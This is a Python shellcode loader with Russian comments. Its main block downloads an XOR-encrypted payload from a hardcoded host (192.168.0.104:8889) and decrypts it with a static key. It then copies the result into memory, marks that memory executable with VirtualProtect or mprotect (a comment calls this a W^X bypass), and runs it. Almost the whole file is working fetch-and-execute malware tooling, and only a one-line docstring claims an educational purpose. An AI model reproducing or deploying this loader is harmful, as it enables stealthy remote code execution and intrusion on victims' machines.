import ctypes
import urllib.request
import sys

PAGE_SIZE = 4096

# === СТАТИЧЕСКИЙ КЛЮЧ (должен совпадать в шифровальщике!) ===
XOR_KEY = b"Sup3rS3cr3tK3y_2024!@#$%^&*()"


def xor_crypt(data: bytes, key: bytes) -> bytes:
    key_len = len(key)
    return bytes(data[i] ^ key[i % key_len] for i in range(len(data)))


def _align(n: int, a: int = PAGE_SIZE) -> int:
    """Выравнивает размер по границе страницы."""
    return (n + a - 1) & ~(a - 1)


def load_shellcode(shellcode: bytes):
    """
    Загружает и выполняет шеллкод в памяти.
    ВНИМАНИЕ: только для образовательных целей / тестирования
    в изолированной среде.
    """
    if not shellcode:
        raise ValueError("empty shellcode")

    size = _align(len(shellcode))

    if sys.platform == "win32":
        # ---------- Windows ----------
        kernel32 = ctypes.windll.kernel32

        # ВАЖНО: без restype 64-битный указатель усекается до 32 бит
        kernel32.VirtualAlloc.restype = ctypes.c_void_p
        kernel32.VirtualAlloc.argtypes = [
            ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.c_ulong
        ]
        kernel32.VirtualProtect.restype = ctypes.c_bool
        kernel32.VirtualProtect.argtypes = [
            ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong,
            ctypes.POINTER(ctypes.c_ulong)
        ]

        MEM_COMMIT, MEM_RESERVE = 0x1000, 0x2000
        PAGE_READWRITE    = 0x04
        PAGE_EXECUTE_READ = 0x20

        ptr = kernel32.VirtualAlloc(
            0, size,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        )
        if not ptr:
            raise OSError("VirtualAlloc failed")

        ctypes.memmove(ptr, shellcode, len(shellcode))

        old = ctypes.c_ulong(0)
        if not kernel32.VirtualProtect(
            ptr, size, PAGE_EXECUTE_READ, ctypes.byref(old)
        ):
            raise OSError("VirtualProtect failed")

        ctypes.CFUNCTYPE(None)(ptr)()
        return

    # ---------- Linux / macOS ----------
    PROT_READ, PROT_WRITE, PROT_EXEC = 0x1, 0x2, 0x4
    MAP_PRIVATE   = 0x02
    MAP_ANONYMOUS = 0x20 if sys.platform.startswith("linux") else 0x1000

    libc = ctypes.CDLL(None)
    libc.mmap.restype  = ctypes.c_void_p
    libc.mmap.argtypes = [
        ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int,
        ctypes.c_int, ctypes.c_int, ctypes.c_long,
    ]
    libc.mprotect.restype  = ctypes.c_int
    libc.mprotect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int]

    # 1) RW память
    ptr = libc.mmap(
        0, size,
        PROT_READ | PROT_WRITE,
        MAP_PRIVATE | MAP_ANONYMOUS,
        -1, 0,
    )
    if ptr == ctypes.c_void_p(-1).value:
        raise OSError("mmap failed")

    # 2) копируем шеллкод
    ctypes.memmove(ptr, shellcode, len(shellcode))

    # 3) переключаем в RX (обход W^X)
    if libc.mprotect(ptr, size, PROT_READ | PROT_EXEC) != 0:
        raise OSError("mprotect failed")

    # 4) вызов
    ctypes.CFUNCTYPE(None)(ptr)()


if __name__ == "__main__":
    url = "http://192.168.0.104:8889/payload.bin"
    req = urllib.request.Request(url, headers={"User-Agent": "loader/1.0"})
    with urllib.request.urlopen(req, timeout=10) as response:
        encrypted = response.read()

    if not encrypted or encrypted[:1] == b"<":
        raise SystemExit("bad payload (empty or HTML response)")

    # Расшифровка XOR-ключом (та же операция, что и шифрование)
    shellcode = xor_crypt(encrypted, XOR_KEY)

    load_shellcode(shellcode)